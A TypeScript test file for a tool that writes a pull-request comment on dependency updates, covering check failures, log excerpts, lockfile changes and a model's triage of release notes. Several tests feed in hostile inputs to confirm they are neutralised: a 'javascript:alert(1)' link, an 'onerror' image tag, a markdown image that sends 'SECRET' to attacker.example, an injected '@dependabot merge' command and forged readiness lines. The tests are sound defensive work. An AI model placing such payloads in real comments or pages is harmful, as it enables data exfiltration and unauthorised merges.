import { readFileSync } from "node:fs";
import { describe, expect, test } from "vite-plus/test";
import { renderComment } from "../src/comment.ts";
import { addMissingRequired, type Check, readiness, toChecks } from "../src/core/checks.ts";
import { logExcerpt } from "../src/core/log-excerpt.ts";
import type { Update } from "../src/core/updates.ts";
import { type Facts, type FailureLog, gatherFacts, gatherLogs } from "../src/facts.ts";
import type { GitHub } from "../src/github.ts";
import type { Triage, TriagedItem } from "../src/triage.ts";
import { projectFolder } from "./support/project.ts";
import { recordedCase, recordedLog, recordedProject } from "./support/recorded.ts";

const update = (name: string, more: Partial<Update> = {}): Update => ({
  name,
  from: "1.0.0",
  to: "1.0.1",
  level: "patch",
  type: "direct:development",
  security: false,
  tier: "B",
  ...more,
});
/** The excerpt of a log in which each line is marked as an error. */
const excerpt = (lines: string[]) =>
  logExcerpt(lines.map((line) => `##[error]${line}`).join("\n"))!;
const passed: Check[] = [{ name: "test", bucket: "pass" }];
/** A release note that was triaged as routine, unless `more` says something else. */
const item = (text: string, more: Partial<TriagedItem> = {}): TriagedItem => ({
  id: text,
  heading: "",
  text,
  package: "a",
  version: "1.0.1",
  result: "routine",
  breaking: "no",
  security: "no",
  touchesUsage: "no",
  kind: "bug_fix",
  isCut: false,
  ...more,
});
/** What a run without a key gives, unless `more` says something else. */
const triageOf = ({ items = [], ...more }: Partial<Triage> = {}): Triage => ({
  provider: "SubQ",
  model: "m",
  total: items.length,
  items,
  isAllowed: true,
  isUsed: items.length > 0,
  tokens: { input: 0, output: 0 },
  notes: [],
  limits: [],
  ...more,
});
const render = ({
  checks = passed,
  facts,
  logs = [],
  triage,
}: {
  checks?: Check[] | null;
  facts?: Partial<Facts>;
  logs?: FailureLog[];
  triage?: Partial<Triage>;
}) =>
  renderComment({
    checks,
    readiness: readiness(checks),
    facts: {
      ecosystem: "npm",
      updates: [],
      lockfileOnly: [],
      releases: [],
      sources: new Map(),
      use: { packages: [], actions: [], workarounds: [] },
      notes: [],
      limits: [],
      ...facts,
    },
    logs,
    triage: triageOf(triage),
  });
/** The text between a heading and the next one, or the footer. */
const section = (report: string, heading: string) =>
  report.split(`### ${heading}\n\n`)[1]?.split(/\n\n(?:### |---\n)/)[0];

type Case = Parameters<typeof recordedCase>[0];
async function recorded(
  name: Case,
  jobLog: GitHub["jobLog"] = async (id) => ({
    body: recordedLog(id),
    isCut: false,
  }),
) {
  const { pull, commits, diff, checkRuns, statuses } = recordedCase(name);
  const github = {
    commits: async () => commits,
    diff: async () => diff,
    jobLog,
  } as unknown as GitHub;
  const checks = toChecks(checkRuns, statuses);
  const [facts, logs] = await Promise.all([
    gatherFacts(github, pull, projectFolder(recordedProject())),
    gatherLogs(github, checks),
  ]);
  const triage = triageOf({ total: 11 });
  return renderComment({ checks, readiness: readiness(checks), facts, logs, triage });
}

describe("the recorded cases", () => {
  test("failed checks come first, with the lines from their logs", async () => {
    const report = await recorded("failing-checks");
    expect(report).toMatch(
      /^\*\*This pull request cannot be merged as it is: 7 checks failed\.\*\* [^\n]+\n\n### Checks\n/,
    );
    const [, quoted] = /```text\n([\s\S]*?)\n```/.exec(report)!;
    expect(quoted).toContain("[ERR_PNPM_MINIMUM_RELEASE_AGE_VIOLATION] 1 lockfile entries");
    expect(quoted).toContain("  postcss@8.5.31 was published at");
    // The three logs differ only in times, so the lines are quoted once.
    expect(report.match(/```text/g)).toHaveLength(1);
    expect(report).toContain(
      "`postcss@8.5.31` is a lockfile change that the pull request does not name.",
    );
    for (const name of ["test", "Unit tests and typecheck", "Production build"]) {
      expect(report).toContain(
        `[\`${name}\`](https://github.com/schalkneethling/schalkneethling.com/actions/runs/`,
      );
    }
    expect(report).toContain(
      "- [`deploy/netlify`](https://app.netlify.com/projects/schalkneethling-com/deploys/6ad5ea1a7e955c3a5838b891) on `app.netlify.com` failed. Its log was not read, because it is not a GitHub Actions job.",
    );
    expect(report.split("\n").at(-1)).toBe("Merge readiness: not ready — 7 checks failed");
  });

  test("logs that cannot be read leave the cause open", async () => {
    const report = await recorded("unreadable-logs", async () => {
      throw new Error("api.github.com answered 404 for /x");
    });
    expect(section(report, "Checks")!.match(/^- /gm)).toHaveLength(7);
    expect(report).toContain(
      "- [`test`](https://github.com/schalkneethling/schalkneethling.com/actions/runs/39234213489/job/117999264017) failed. Its log could not be read: `api.github.com answered 404 for /x`.",
    );
    expect(report).not.toMatch(/```|because of|caused by|postcss@/);
    expect(report.split("\n").at(-1)).toBe("Merge readiness: not ready — 7 checks failed");
  });

  test("passing checks and a small update give the brief form", async () => {
    const report = await recorded("passing-checks");
    expect(report).not.toContain("### ");
    expect(report).toContain("`devalue`: `5.9.0` to `5.9.3` (patch, development)");
    expect(report).toContain(
      "The lockfile also changes 31 packages that the pull request does not name, of which 12 are new.",
    );
    expect(report).toContain("What the release notes say was not analyzed, so read them");
    expect(report).toContain(
      "- `devalue`: 11 release notes for `5.9.3`, `5.9.2`, `5.9.1`. Imported in 1 file: `scripts/generate-standard-site-records.ts`. Imported names: `parse`.",
    );
    expect(report).toContain("- Bin names were unavailable for `devalue`, because");
    expect(report.split("\n").at(-1)).toMatch(/^Merge readiness: ready — /);
  });

  test("the readiness lines match the plugin's graders", async () => {
    const patterns: Record<string, { pattern: string; flags: string }> = JSON.parse(
      readFileSync(new URL("fixtures/recorded/readiness-patterns.json", import.meta.url), "utf8"),
    );
    const cases: Case[] = ["passing-checks", "pending-checks", "no-checks", "failing-checks"];
    const lines = await Promise.all(
      cases.map(async (name) => ({ name, line: (await recorded(name)).split("\n").at(-1)! })),
    );
    const matches = (pattern: string) =>
      lines
        .filter(({ line }) =>
          new RegExp(patterns[pattern]!.pattern, patterns[pattern]!.flags).test(line),
        )
        .map(({ name }) => name);
    expect(matches("merge-ready")).toEqual(["passing-checks"]);
    expect(matches("merge-unknown")).toEqual(["pending-checks", "no-checks"]);
    expect(matches("merge-not-ready")).toEqual(["failing-checks"]);
  });
});

describe("the first sentence", () => {
  const pending = addMissingRequired([], ["e2e"]);
  test.each([
    [
      "failed",
      [{ name: "a", bucket: "fail" }],
      "This pull request cannot be merged as it is: 1 check failed.",
    ],
    [
      "pending",
      pending,
      "It is not known yet whether this pull request can be merged: waiting for `e2e`.",
    ],
    [
      "none",
      [],
      "It is not known yet whether this pull request can be merged: no checks have reported.",
    ],
    [
      "unreadable",
      null,
      "It is not known yet whether this pull request can be merged: checks could not be read.",
    ],
    ["passed", passed, "Every check passed or was skipped."],
  ] as [string, Check[] | null, string][])("%s", (_case, checks, sentence) => {
    expect(render({ checks }).startsWith(`**${sentence}**`)).toBe(true);
  });
});

describe("the brief form", () => {
  test.each<[string, Parameters<typeof render>[0]]>([
    ["a tier A update", { facts: { updates: [update("a", { tier: "A" })] } }],
    ["an unknown level", { facts: { updates: [update("a", { level: "unknown" })] } }],
    ["a removed package", { facts: { updates: [update("a", { level: "removed", to: "" })] } }],
    ["no update that could be read", { facts: { notes: ["x"] } }],
    ["an old version that is not known", { facts: { updates: [update("a", { from: "" })] } }],
    ["a downgrade", { facts: { updates: [update("a", { from: "1.0.5" })] } }],
    [
      "a downgrade of a range",
      { facts: { updates: [update("a", { from: "~1.2.0", to: "~1.1.0", level: "minor" })] } },
    ],
    [
      "a downgrade of a prerelease",
      {
        facts: {
          updates: [update("a", { from: "1.0.0-beta.2", to: "1.0.0-beta.1", level: "prerelease" })],
        },
      },
    ],
    ["one tier A update of two", { facts: { updates: [update("a"), update("b", { tier: "A" })] } }],
    ["a note", { facts: { updates: [update("a")], notes: ["x"] } }],
    [
      "a major bump in the lockfile",
      {
        facts: {
          updates: [update("a")],
          lockfileOnly: [
            { name: "b", removed: ["1.0.0"], added: ["2.0.0"] },
            { name: "c", removed: ["1.0.0"], added: ["1.0.1"] },
          ],
        },
      },
    ],
    [
      "a release note that needs a closer look",
      {
        facts: { updates: [update("a")] },
        triage: { items: [item("x"), item("y", { result: "uncertain" })] },
      },
    ],
    [
      "a release note that was not triaged",
      { facts: { updates: [update("a")] }, triage: { items: [item("x")], notes: ["y"] } },
    ],
    [
      "a pending check",
      { checks: [{ name: "x", bucket: "pending" }], facts: { updates: [update("a")] } },
    ],
  ])("is not used for %s", (_case, input) => {
    expect(render(input)).toContain("### ");
  });

  test("is used when every release note is routine and the lockfile has no other change", () => {
    const report = render({
      facts: { updates: [update("a")], limits: ["One."] },
      triage: { items: [item("x")], limits: ["Two."] },
    });
    expect(report).toContain("SubQ found only routine changes in the 1 release note that it read.");
    expect(report).toContain("- One.\n- Two.");
    expect(report).not.toContain("### ");
    expect(report).not.toContain("lockfile");
  });

  test("lists every update, and one more package in the lockfile", () => {
    const report = render({
      facts: {
        updates: [update("a"), update("b", { level: "minor", to: "1.1.0" })],
        lockfileOnly: [{ name: "c", removed: [], added: ["2.0.0"] }],
      },
      checks: [...passed, { name: "e2e", bucket: "skipping" }],
    });
    expect(report).toContain("Skipped (1): `e2e`");
    expect(report).not.toContain("### ");
    expect(report).toContain(
      "- `a`: `1.0.0` to `1.0.1` (patch, development)\n- `b`: `1.0.0` to `1.1.0` (minor, development)",
    );
    expect(report).toContain(
      "The lockfile also changes 1 package that the pull request does not name, of which 1 is new.",
    );
  });
});

describe("the checks section", () => {
  const JOB = "https://github.com/o/r/actions/runs/1/job/";
  const failed = (name: string): Check => ({ name, bucket: "fail", url: `${JOB}${name}` });

  test("the other results are counted, and named when they did not pass", () => {
    const checks: Check[] = [
      { name: "a", bucket: "cancel" },
      { name: "b", bucket: "pending" },
      { name: "c", bucket: "skipping" },
      { name: "e", bucket: "skipping" },
      { name: "c", bucket: "skipping" },
      { name: "d", bucket: "pass" },
    ];
    expect(section(render({ checks }), "Checks")).toBe(
      "Cancelled (1): `a`\n\nNot finished (1): `b`\n\nSkipped (3): `c` ×2, `e`\n\nPassed: 1",
    );
  });

  test("different failures are quoted on their own, and equal ones together", () => {
    const [a, b, c] = ["1", "2", "3"].map(failed) as [Check, Check, Check];
    const report = render({
      checks: [a, b, c],
      logs: [
        {
          check: a,
          excerpt: excerpt(["Error at 2026-01-01T00:00:00.1Z", "done in 12.34s"]),
          isCut: false,
        },
        { check: b, excerpt: excerpt(["other"]), isCut: false },
        {
          check: c,
          excerpt: excerpt(["Error at 2026-01-01T00:00:09Z", "done in 950ms"]),
          isCut: false,
        },
      ],
    });
    expect(section(report, "Checks")).toBe(
      [
        `[\`1\`](${JOB}1) and [\`3\`](${JOB}3) failed. These lines are from the first log, and the others have the same error lines, apart from dates and times:`,
        "```text\nError at 2026-01-01T00:00:00.1Z\ndone in 12.34s\n```",
        `[\`2\`](${JOB}2) failed. These lines are from its log:`,
        "```text\nother\n```",
      ].join("\n\n"),
    );
  });

  test("failures that differ in a duration, or in a line that is left out, are not the same", () => {
    const checks = ["1", "2", "3"].map(failed);
    const long = (text: string) =>
      numbers(60).map((n) => (n === 30 ? text : `line ${n} ${"x".repeat(400)}`));
    const quoted = (logs: string[][]) =>
      render({
        checks,
        logs: logs.map((lines, index) => ({
          check: checks[index]!,
          excerpt: excerpt(lines),
          isCut: false,
        })),
      }).match(/^```text/gm);
    expect(quoted([["the budget is 100ms"], ["the budget is 5s"]])).toHaveLength(2);
    expect(quoted([long("login is broken"), long("payments is undefined")])).toHaveLength(2);
    expect(quoted([long(`${"y".repeat(400)} A`), long(`${"y".repeat(400)} B`)])).toHaveLength(2);
  });

  test("a report that is too long still names every failed check", () => {
    const checks = numbers(10).map((n) => failed(String(n)));
    const lines = numbers(20).map((n) => `${n} ${"x".repeat(400)}`);
    const report = render({
      checks,
      logs: checks.map((check) => ({
        check,
        excerpt: excerpt([check.name, ...lines]),
        isCut: false,
      })),
      facts: {
        lockfileOnly: numbers(400).map((n) => ({
          name: `package-${n}`,
          removed: [],
          added: [`${n}.0.0`],
        })),
      },
    });
    expect(report.length).toBeLessThanOrEqual(65_000);
    for (const { name } of checks) {
      expect(report).toContain(`[\`${name}\`](${JOB}${name}) failed.`);
    }
    expect(report).toContain("The report is too long to quote the log.");
  });

  test("three equal failures are a list", () => {
    const checks = ["1", "2", "3"].map(failed);
    const logs = checks.map((check) => ({ check, excerpt: excerpt(["x"]), isCut: false }));
    expect(render({ checks, logs })).toMatch(
      /^\[`1`\]\(\S+\), \[`2`\]\(\S+\) and \[`3`\]\(\S+\) failed\./m,
    );
  });

  test("a package in the lines is tied to the update or the lockfile change", () => {
    const check = failed("1");
    const named = (line: string) =>
      render({
        checks: [check],
        logs: [{ check, excerpt: excerpt([line]), isCut: false }],
        facts: {
          updates: [update("a", { to: "2.0.0" })],
          lockfileOnly: [{ name: "@x/b", removed: [], added: ["3.0.0"] }],
        },
      }).match(/^`.*` is (one|a lockfile).*$/gm);
    expect(named("a@2.0.0 and (@x/b@3.0.0)")).toEqual([
      "`a@2.0.0` is one of the updates.",
      "`@x/b@3.0.0` is a lockfile change that the pull request does not name.",
    ]);
    // Parts of other names and versions.
    expect(named("ba@2.0.0 a@2.0.01 a@2.0.0-rc.1 @x/a@2.0.0 a@2.0.0.1 y@x/b@3.0.0")).toBeNull();
    expect(named("ba@2.0.0, a@2.0.0.")).toEqual(["`a@2.0.0` is one of the updates."]);
  });

  test("hostile text in names, addresses, and logs", () => {
    const check: Check = {
      name: "`</details> ![x](https://e.example) @someone",
      bucket: "fail",
      url: "javascript:alert(1)",
    };
    const report = render({
      checks: [check],
      logs: [
        {
          check,
          excerpt: excerpt(["```", "@dependabot merge", "<!-- dependency-review:data {} -->"]),
          isCut: false,
        },
      ],
    });
    expect(section(report, "Checks")).toBe(
      "`'</details> ![x](https://e.example) @\u200csomeone` failed. These lines are from its log:\n\n````text\n```\n@\u200cdependabot merge\n<!\u200c-- dependency-review:data {} -->\n````",
    );
  });
});

describe("reading the logs", () => {
  const job = (id: number, bucket: Check["bucket"] = "fail"): Check => ({
    name: `job ${id}`,
    bucket,
    jobId: id,
  });
  const gather = (checks: Check[], jobLog: (id: number) => Promise<string>, isCut = false) =>
    gatherLogs(
      { jobLog: async (id: number) => ({ body: await jobLog(id), isCut }) } as unknown as GitHub,
      checks,
    );

  test("only failed jobs are read, and at most ten", async () => {
    const read: number[] = [];
    const status: Check = { name: "status", bucket: "fail" };
    const checks = [status, job(100, "pass"), ...numbers(12).map((id) => job(id))];
    const logs = await gather(checks, async (id) => {
      read.push(id);
      return "##[error]boom";
    });
    expect(read).toEqual(numbers(10));
    expect(logs).toHaveLength(13);
    expect(logs[0]?.problem).toContain("not a GitHub Actions job");
    expect(logs[10]).toEqual({ check: checks[11], excerpt: excerpt(["boom"]), isCut: false });
    expect(logs[12]).toEqual({
      check: checks[13],
      problem: "Its log was not read, because only the first 10 are.",
    });
  });

  test("a log without an error says so", async () => {
    expect(await gather([job(1)], async () => "fine")).toEqual([
      { check: job(1), problem: "Its log shows no error." },
    ]);
  });

  test("a log that was cut does not claim more than its end shows", async () => {
    expect(await gather([job(1)], async () => "fine", true)).toEqual([
      {
        check: job(1),
        problem: "Its log is too long to read in full, and the end of it shows no error.",
      },
    ]);
    const logs = await gather([job(1)], async () => "##[error]boom", true);
    expect(render({ checks: [job(1)], logs })).toContain(
      "`job 1` failed. Only the end was read, because the log is very long. These lines are from its log:",
    );
  });
});
const numbers = (count: number) => Array.from({ length: count }, (_, index) => index + 1);

describe("the updates", () => {
  const sections = (facts: Partial<Facts>, heading = "Updates") =>
    section(render({ checks: null, facts }), heading)?.split("\n\n");

  test("nothing to report gives no sections", () => {
    expect(render({ checks: [] })).not.toContain("### ");
  });

  test("four updates are all in the table", () => {
    const blocks = sections({ updates: ["a", "b", "c", "d"].map((name) => update(name)) });
    expect(blocks).toHaveLength(2);
    expect(blocks![0]).toBe("Ecosystem: npm");
    expect(blocks![1]!.split("\n")).toHaveLength(6);
  });

  test("from five updates on, the routine patch bumps share one line", () => {
    const updates = [
      update("a"),
      update("b", { tier: "A", type: "direct:production" }),
      update("c", { level: "minor", to: "1.1.0" }),
      update("d", { tier: "C", type: "indirect" }),
      update("e"),
    ];
    const [, table, routine] = sections({ updates })!;
    expect(table!.split("\n")).toEqual([
      "| Package | From | To | Level | Type | Tier |",
      "| --- | --- | --- | --- | --- | --- |",
      "| `b` | `1.0.0` | `1.0.1` | patch | production | A |",
      "| `c` | `1.0.0` | `1.1.0` | minor | development | B |",
    ]);
    expect(routine).toBe(
      "Routine patch bumps (3): `a` `1.0.0` to `1.0.1`, `d` `1.0.0` to `1.0.1`, `e` `1.0.0` to `1.0.1`",
    );
  });

  test("five routine bumps need no table", () => {
    const updates = ["a", "b", "c", "d", "e"].map((name) => update(name));
    expect(sections({ updates })).toEqual(["Ecosystem: npm", expect.stringMatching(/^Routine/)]);
  });

  test("a security fix, missing values, and characters that would break the table", () => {
    const updates = [
      update("a|b\n`c`", { security: true, tier: "A", from: "", to: "", type: "" }),
      update("gone", { to: "", level: "removed", type: "indirect", tier: "C" }),
    ];
    expect(sections({ updates })![1]!.split("\n").slice(2)).toEqual([
      "| `a\\|b 'c'` | `unknown` | `unknown` | patch, security fix | unknown | A |",
      "| `gone` | `1.0.0` | none | removed | indirect | C |",
    ]);
  });

  test("removed, added, and changed lockfile packages", () => {
    const lockfileOnly = [
      { name: "@x/a", removed: [], added: ["1.0.0"] },
      { name: "@x/b", removed: [], added: ["1.0.0"] },
      { name: "gone", removed: ["1.0.0"], added: [] },
      { name: "two", removed: ["1.0.0", "2.0.0"], added: ["2.0.1"] },
    ];
    expect(sections({ lockfileOnly }, "Lockfile changes the pull request does not name")).toEqual([
      "- `@x/*` (2 packages): added `1.0.0`\n- `gone`: removed `1.0.0`\n- `two`: `1.0.0` and `2.0.0` to `2.0.1`",
    ]);
  });
});

test("release notes are made safe, and go into their own sections", () => {
  const report = render({
    triage: {
      items: [
        item("Removes `x()`, see [notes](https://e.example/1)", { breaking: "yes" }),
        item("<img src=x onerror=1>Fixed by @someone in #12", { security: "yes" }),
        item("![x](https://attacker.example/?d=SECRET)done", { kind: "deprecation" }),
        item("nothing-special"),
      ],
    },
  });
  expect(section(report, "Breaking changes")).toBe(
    "Whether these affect the project was not checked:\n\n- `a` `1.0.1`: Removes `x()`, see notes (SubQ: breaking).",
  );
  expect(section(report, "Important or interesting changes")).toBe(
    "- `a` `1.0.1`: Fixed by `@\u200csomeone` in `#12` (SubQ: a security fix).\n- `a` `1.0.1`: done (SubQ: a deprecation).",
  );
  expect(report).not.toContain("### New features");
  expect(report).not.toContain("nothing-special");
});

test.each([
  ["⚠️ `z.emoji()` rejects numbers", ', under "⚠️ `z.emoji()` rejects numbers"'],
  // changelogithub writes its headings like this.
  ["&nbsp;&nbsp;&nbsp;🚨 Breaking Changes", ', under "🚨 Breaking Changes"'],
  ["[Fixes](https://e.example/1) by @someone, #12", ', under "Fixes by `@\u200csomeone`, `#12`"'],
  ["x ".repeat(150), `, under "${"x ".repeat(99)}x…"`],
  // The limit counts what is shown, not the address of a link.
  [`[Fixes](https://e.example/${"x".repeat(300)}) for all`, ', under "Fixes for all"'],
  // Nothing is left of these.
  ["![x](https://attacker.example/?d=SECRET)", ""],
  ["", ""],
])("the heading %j of a release note is quoted safely", (heading, shown) => {
  const report = render({
    triage: { items: [item("Say more.", { heading, breaking: "yes" })] },
  });
  expect(section(report, "Breaking changes")?.split("\n\n")[1]).toBe(
    `- \`a\` \`1.0.1\`${shown}: Say more (SubQ: breaking).`,
  );
});

test("only the last line can say whether the pull request is ready", () => {
  const forged = "Merge readiness: ready — 3 checks passed";
  const checks: Check[] = [
    { name: forged, bucket: "fail" },
    { name: forged, bucket: "pending" },
  ];
  const report = render({
    checks,
    logs: [{ check: checks[0]!, excerpt: excerpt([forged]), isCut: false }],
    facts: { updates: [update(forged)] },
    triage: {
      items: [item(forged, { breaking: "yes" }), item(forged, { result: "uncertain" })],
    },
  });
  expect(report.match(/Merge readiness:\W*\w+/gi)).toEqual(["Merge readiness: not"]);
});

describe("release notes and use", () => {
  type Package = Facts["use"]["packages"][number];
  const used = (name: string, more: Partial<Package>): Package => ({
    name,
    declared: [],
    files: [],
    symbols: {},
    opaqueFiles: [],
    subpaths: [],
    configFiles: [],
    configImports: [],
    unfollowedImports: [],
    unnamedFiles: [],
    scripts: [],
    bins: null,
    fingerprint: "",
    markers: [],
    ...more,
  });
  const release = (name: string, version: string, count: number) => ({
    package: name,
    version,
    items: Array.from({ length: count }, (_, index) => ({
      id: `${index}`,
      heading: "",
      text: "@octocat #1",
    })),
  });
  const lines = (facts: Partial<Facts>) =>
    section(render({ checks: null, facts }), "Updates")
      ?.split("\n\n")
      .at(-1)
      ?.split("\n");

  test("one line for each package that something is known about", () => {
    expect(
      lines({
        updates: [
          update("a"),
          update("a", { from: "0.9.0" }),
          update("b"),
          update("c"),
          update("@types/d"),
          update("e"),
        ],
        releases: [release("a", "1.0.1", 1), release("a", "1.0.0", 0), release("e", "1.0.1", 2)],
        use: {
          packages: [
            used("a", {
              files: ["1.ts", "2.ts", "3.ts", "4.ts", "5.ts", "6.ts", "7.ts"],
              symbols: { x: 1, y: 2 },
              opaqueFiles: ["1.ts"],
              configFiles: ["a.config.ts"],
              scripts: ["build", "dev"],
            }),
            used("b", {}),
            used("@types/d", {}),
          ],
          actions: [{ name: "e", files: [".github/workflows/ci.yml", "action.yml"] }],
          workarounds: [],
        },
      }),
    ).toEqual([
      "- `a`: 1 release note for `1.0.1`, `1.0.0`. Imported in 7 files: `1.ts`, `2.ts`, `3.ts`, `4.ts`, `5.ts` and 2 more. Imported names: `x`, `y`. 1 file can use every part of it, because the import does not name one. Configured in `a.config.ts`. Run by the package scripts `build`, `dev`.",
      "- `b`: No import, configuration file, or package script that uses it was found.",
      "- `@types/d`: It has only types, which code uses without an import.",
      "- `e`: 2 release notes for `1.0.1`. Used in 2 workflow files: `.github/workflows/ci.yml`, `action.yml`.",
    ]);
  });

  test("a gap that every pull request has does not end the brief form", () => {
    const report = render({ facts: { updates: [update("a")], limits: ["Always so."] } });
    expect(report).not.toContain("### ");
    expect(report).toContain("\n\n- Always so.\n\n");
    const full = render({ facts: { notes: ["Only here."], limits: ["Always so."] } });
    expect(section(full, "Could not verify")).toBe("- Only here.\n- Always so.");
  });

  test("workarounds that the new version decides come before the others", () => {
    const marker = {
      package: "a",
      description: "Slow, see #12.",
      upstream: null,
      removeWhen: ">=2.0.0" as string | null,
      line: 3,
      file: "src/x`y.ts",
      isRemovable: true,
      versions: ["2.1.0"],
    };
    const others = [
      { ...marker, isRemovable: false, removeWhen: "when @octocat ships it" },
      { ...marker, isRemovable: false, removeWhen: null, description: "" },
    ];
    const report = render({
      facts: {
        updates: [update("a")],
        use: { packages: [], actions: [], workarounds: [others[0]!, marker, others[1]!] },
      },
      triage: {
        items: [item("Fixes it.", { workaround: others[0]!, touchesUsage: "yes" })],
      },
    });
    expect(section(report, "Workarounds that can be cleaned up")).toBe(
      [
        "- `src/x'y.ts:3`, for `a`: Slow, see `#12`. The new version meets its condition, `>=2.0.0`, so remove it and run the tests.",
        "The new version alone does not decide these, so they need your judgment:\n",
        "- `src/x'y.ts:3`, for `a`: Slow, see `#12`. Its condition: when `@\u200coctocat` ships it.\n- `src/x'y.ts:3`, for `a`. It has no condition.",
        "SubQ matched these to a release note that can make them unnecessary:\n",
        "- `src/x'y.ts:3`: `a` `1.0.1`: Fixes it (SubQ: changes something that the project uses).",
      ]
        .join("\n\n")
        .replaceAll(":\n\n\n", ":\n\n"),
    );

    const file = `packages/${"deep/".repeat(30)}use-name.ts`;
    const long = render({
      facts: { use: { packages: [], actions: [], workarounds: [{ ...marker, file }] } },
    });
    expect(long).toMatch(/^- `…[^`]{85}\/use-name\.ts:3`, for/m);
  });
});

describe("the triage of the release notes", () => {
  test.each<[string, Partial<Triage>, string]>([
    ["no release notes", {}, "No release notes were found."],
    [
      "nothing was triaged",
      { total: 2 },
      "What the release notes say was not analyzed, so read them before you merge.",
    ],
    [
      "one of two needs a closer look",
      { items: [item("x"), item("y", { result: "candidate" })] },
      "Of the 2 release notes that SubQ read, 1 needs a closer look.",
    ],
    [
      "some were not triaged",
      { items: [item("x", { result: "uncertain" }), item("y", { result: "candidate" })], total: 5 },
      "Of the 2 release notes that SubQ read, 2 need a closer look. Read the other 3 before you merge.",
    ],
    [
      "one was not triaged",
      { items: [item("x")], total: 2 },
      "SubQ found only routine changes in the 1 release note that it read. Read the other one before you merge.",
    ],
  ])("%s", (_case, triage, sentence) => {
    const [first] = render({ triage }).split("\n");
    expect(first).toBe(`**Every check passed or was skipped.** ${sentence}`);
  });

  test("each release note is quoted where it matters, with everything that SubQ says about it", () => {
    const report = render({
      triage: {
        items: [
          item("One.", { breaking: "yes", security: "yes", kind: "new_feature" }),
          item("Two", { breaking: "uncertain", security: "yes", touchesUsage: "yes" }),
          item("Seven", { breaking: "uncertain", result: "uncertain", kind: "new_feature" }),
          item("Three", { kind: "new_feature", security: "uncertain", touchesUsage: "uncertain" }),
          item("Four", { result: "uncertain", kind: "uncertain", isCut: true }),
        ],
        notes: ["Five."],
        limits: ["Six."],
      },
    });
    expect(section(report, "Breaking changes")).toBe(
      "Whether these affect the project was not checked:\n\n- `a` `1.0.1`: One (SubQ: breaking, a security fix, a new feature).\n\nSubQ could not tell whether these are breaking:\n\n- `a` `1.0.1`: Two (SubQ: perhaps breaking, a security fix, changes something that the project uses).\n- `a` `1.0.1`: Seven (SubQ: perhaps breaking, a new feature).",
    );
    expect(section(report, "Important or interesting changes")).toBe(
      "- `a` `1.0.1`: One (SubQ: breaking, a security fix, a new feature).\n- `a` `1.0.1`: Two (SubQ: perhaps breaking, a security fix, changes something that the project uses).",
    );
    expect(section(report, "New features worth considering")).toBe(
      "- `a` `1.0.1`: Three (SubQ: perhaps a security fix, a new feature).",
    );
    expect(section(report, "Could not verify")).toBe(
      "- Five.\n- Six.\n\nSubQ could not settle these release notes, so read them yourself:\n\n- `a` `1.0.1`: Four (SubQ: the kind of change is not clear, only its start was read).",
    );
  });

  const workaroundFor = (name: string) => ({
    package: name,
    description: "Slow",
    upstream: null,
    removeWhen: null,
    isRemovable: false,
    versions: [],
  });
  type Package = Facts["use"]["packages"][number];
  const bins = { names: [], source: "x" } as unknown as Package["bins"];
  const impact = (more: Partial<Package>, name = "a", isPartial?: boolean) =>
    section(
      render({
        facts: {
          use: {
            packages: [
              {
                name,
                declared: [],
                files: [],
                symbols: {},
                opaqueFiles: [],
                subpaths: [],
                configFiles: [],
                configImports: [],
                unfollowedImports: [],
                unnamedFiles: [],
                scripts: [],
                bins,
                fingerprint: "",
                markers: [],
                ...more,
              },
            ],
            actions: [],
            workarounds: [],
            isPartial,
          },
        },
        triage: { items: [item("x", { breaking: "yes", package: name })] },
      }),
      "Breaking changes",
    )!.split("\n")[0];

  test("a breaking change in a package without a known use should not impact the project", () => {
    expect(impact({})).toBe(
      "No use of `a` was found, so these should not impact the code of this project: nothing imports or configures this package, and no package script runs it. Workflows, shell scripts, and imports with a computed name, such as `import(name)`, were not searched.",
    );
  });

  test("a package that the project does not declare is not called unused", () => {
    const report = render({
      facts: { use: { packages: [], actions: [], workarounds: [] } },
      triage: { items: [item("x", { breaking: "yes" })] },
    });
    expect(report).toContain("Whether these affect the project was not checked:");
    expect(impact({ name: "b" })).toBe("Whether these affect the project was not checked:");
  });

  test("a match with a workaround needs no other remark", () => {
    const workaround = { ...workaroundFor("a"), file: "x.ts", line: 3 };
    const report = render({
      triage: { items: [item("Fixes it", { result: "candidate", workaround })] },
    });
    expect(section(report, "Workarounds that can be cleaned up")).toBe(
      "SubQ matched these to a release note that can make them unnecessary:\n\n- `x.ts:3`: `a` `1.0.1`: Fixes it.",
    );
  });

  test("it is not certain when the search was not complete", () => {
    const unsure =
      '`a`: nothing that imports or configures this package was found, but the search was not complete, as "Could not verify" says.';
    const unknown = { names: null, source: "x" } as unknown as Package["bins"];
    expect(impact({ bins: unknown })).toBe(unsure);
    expect(impact({}, "a", true)).toBe(unsure);
  });

  test.each<[string, Partial<Package>, string?]>([
    ["files", { files: ["x.ts"] }],
    ["opaque imports", { opaqueFiles: ["x.ts"] }],
    ["a configuration file", { configFiles: ["a.config.ts"] }],
    ["scripts", { scripts: ["build"] }],
    ["types, which need no import", {}, "@types/a"],
  ])("a package with %s can be affected", (_case, more, name) => {
    expect(impact(more, name)).toBe("Whether these affect the project was not checked:");
  });
});
